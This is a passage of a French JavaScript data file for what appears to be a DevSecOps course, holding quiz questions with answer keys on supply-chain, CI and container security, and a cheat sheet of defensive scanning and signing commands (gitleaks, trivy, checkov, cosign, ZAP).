    { q: "Un secret a été poussé sur un dépôt public il y a 5 minutes. Première action ?", options: ["git push --force pour l'effacer", "Révoquer / faire tourner le secret", "Rendre le dépôt privé", "Ouvrir un ticket"], answer: 1, explain: "Il faut le considérer comme compromis : la rotation prime sur le nettoyage." },
    { q: "Quel outil détecte une injection SQL dans ton propre code Python ?", options: ["Un outil SCA", "Un outil SAST comme Semgrep ou CodeQL", "Dependabot", "cosign"], answer: 1, explain: "" },
    { q: "À quoi sert un SBOM ?", options: ["À signer une image", "À inventorier les composants d'un logiciel pour savoir rapidement s'il est touché par une vulnérabilité", "À chiffrer les secrets", "À tester l'application en fonctionnement"], answer: 1, explain: "Formats standard : CycloneDX, SPDX." },
    { q: "Pourquoi épingler une action GitHub par SHA ?", options: ["Pour la performance", "Un tag peut être déplacé vers du code malveillant, un SHA est immuable", "C'est obligatoire depuis 2024", "Pour éviter Dependabot"], answer: 1, explain: "" },
    { q: "Quel est l'avantage de l'authentification OIDC entre la CI et le cloud ?", options: ["Elle supprime le besoin de RBAC", "Aucun secret longue durée n'est stocké : un jeton éphémère par job", "Elle est plus rapide", "Elle fonctionne sans Internet"], answer: 1, explain: "" },
    { q: "Quelle valeur par défaut recommander pour <code>permissions:</code> d'un workflow ?", options: ["write-all", "contents: read, puis élargir job par job", "Aucune déclaration", "id-token: write partout"], answer: 1, explain: "Moindre privilège." },
    { q: "Pourquoi <code>pull_request_target</code> associé à un checkout du code de la PR est-il dangereux ?", options: ["Il est lent", "Du code d'un contributeur externe s'exécute avec les secrets et un token en écriture", "Il ne déclenche pas les tests", "Il est déprécié"], answer: 1, explain: "Pattern dit « pwn request »." },
    { q: "Comment justifier une exception à une règle Checkov ?", options: ["Désactiver Checkov", "Commentaire <code>#checkov:skip=ID:raison</code> relu en pull request", "Supprimer la ressource", "Ajouter --soft-fail partout"], answer: 1, explain: "L'exception reste locale, visible et traçable." },
    { q: "Avec quel outil applique-t-on une politique Rego à un plan Terraform JSON ?", options: ["tflint", "conftest (OPA)", "terraform validate", "ansible-lint"], answer: 1, explain: "" },
    { q: "Quelle option de Trivy fait échouer le pipeline en cas de vulnérabilité trouvée ?", options: ["--quiet", "--exit-code 1", "--ignore-unfixed", "--format json"], answer: 1, explain: "" },
    { q: "Quel réglage Kubernetes est dangereux ?", options: ["runAsNonRoot: true", "privileged: true", "readOnlyRootFilesystem: true", "capabilities drop ALL"], answer: 1, explain: "" },
    { q: "Que vérifie <code>cosign verify</code> avec <code>--certificate-identity</code> ?", options: ["Que l'image n'a pas de CVE", "Que l'image a été signée par l'identité attendue (dépôt et workflow)", "La taille de l'image", "Que le registre est privé"], answer: 1, explain: "C'est la preuve de provenance." },
    { q: "Pourquoi référencer une image par digest <code>@sha256:</code> plutôt que par tag ?", options: ["C'est plus lisible", "Le digest est immuable, un tag peut être réécrit", "Les tags sont payants", "Pour accélérer le pull"], answer: 1, explain: "" },
    { q: "Un scan DAST actif complet doit être lancé :", options: ["Sur la production aux heures de pointe", "Sur un environnement de préproduction représentatif", "Sur le poste du développeur uniquement", "Jamais"], answer: 1, explain: "Il envoie de vraies charges d'attaque." },
    { q: "Dans STRIDE, un utilisateur qui accède à une fonction d'administration relève de :", options: ["Spoofing", "Tampering", "Elevation of privilege", "Repudiation"], answer: 2, explain: "" },
    { q: "Une CVE 9.8 non atteignable et une CVE 7.5 présente dans CISA KEV et appelée par le code : priorité ?", options: ["La 9.8", "La 7.5", "Aucune", "Peu importe"], answer: 1, explain: "Exploitée activement et atteignable : risque réel." },
    { q: "Meilleure stratégie pour introduire un nouveau scanner sur 200 dépôts ?", options: ["Bloquant partout dès le premier jour", "Informatif d'abord, traitement de l'existant, puis blocage sur les nouveaux défauts critiques", "Uniquement sur un dépôt pour toujours", "Laisser chaque équipe décider si elle l'active"], answer: 1, explain: "Le bruit tue l'adoption." },
    { q: "Où stocker le mot de passe d'une base pour une application en production ?", options: ["Dans le dépôt en base64", "Dans un coffre (Key Vault, Vault), ou mieux, utiliser une identité managée", "Dans le Dockerfile", "Dans le wiki de l'équipe"], answer: 1, explain: "" },
    { q: "Pourquoi exécuter gitleaks aussi en CI si un hook pre-commit existe ?", options: ["Le hook est plus lent", "Le hook local peut être absent ou contourné avec --no-verify", "La CI est gratuite", "Pour doubler les alertes"], answer: 1, explain: "Défense en profondeur." },
  ],

  /* ==================== ANTISÈCHE ==================== */
  cheat: [
    { title: "Secrets", rows: [
      ["pre-commit install", "installer les hooks"],
      ["pre-commit run --all-files", "lancer sur tout le dépôt"],
      ["gitleaks git -v", "scanner l'historique"],
      ["gitleaks dir .", "scanner les fichiers"],
      ["git filter-repo --replace-text", "purger l'historique (après rotation)"],
    ] },
    { title: "Code et dépendances", rows: [
      ["semgrep scan --config auto", "SAST"],
      ["trivy fs --severity HIGH,CRITICAL .", "SCA"],
      ["trivy fs --format cyclonedx -o sbom.json .", "SBOM"],
      ["syft . -o spdx-json", "SBOM SPDX"],
      ["grype sbom:sbom.json", "scanner un SBOM"],
    ] },
    { title: "IaC", rows: [
      ["checkov -d .", "scan Terraform / K8s / Dockerfile"],
      ["trivy config .", "scan de configuration"],
      ["conftest test plan.json", "politiques OPA"],
      ["ansible-lint --profile production", "lint Ansible"],
      ["#checkov:skip=ID:raison", "exception justifiée"],
    ] },
    { title: "Conteneurs et signature", rows: [
      ["trivy image --exit-code 1 --severity CRITICAL img", "porte de qualité"],
      ["cosign sign img@sha256:…", "signer (keyless)"],
      ["cosign verify img --certificate-identity …", "vérifier la provenance"],
      ["hadolint Dockerfile", "lint Dockerfile"],
    ] },
    { title: "GitHub Actions", rows: [
      ["permissions: contents: read", "moindre privilège"],
      ["uses: org/action@<sha40> # vX", "épinglage"],
      ["id-token: write", "OIDC vers le cloud"],
      ["environment: production", "approbation obligatoire"],
      ["zizmor .github/workflows", "audit des workflows"],
    ] },
    { title: "DAST et menaces", rows: [
      ["zap-baseline.py -t URL", "scan passif"],
      ["zap-full-scan.py -t URL", "scan actif (préprod)"],
      ["STRIDE", "Spoofing, Tampering, Repudiation, Info disclosure, DoS, Elevation"],
    ] },
  ],
};
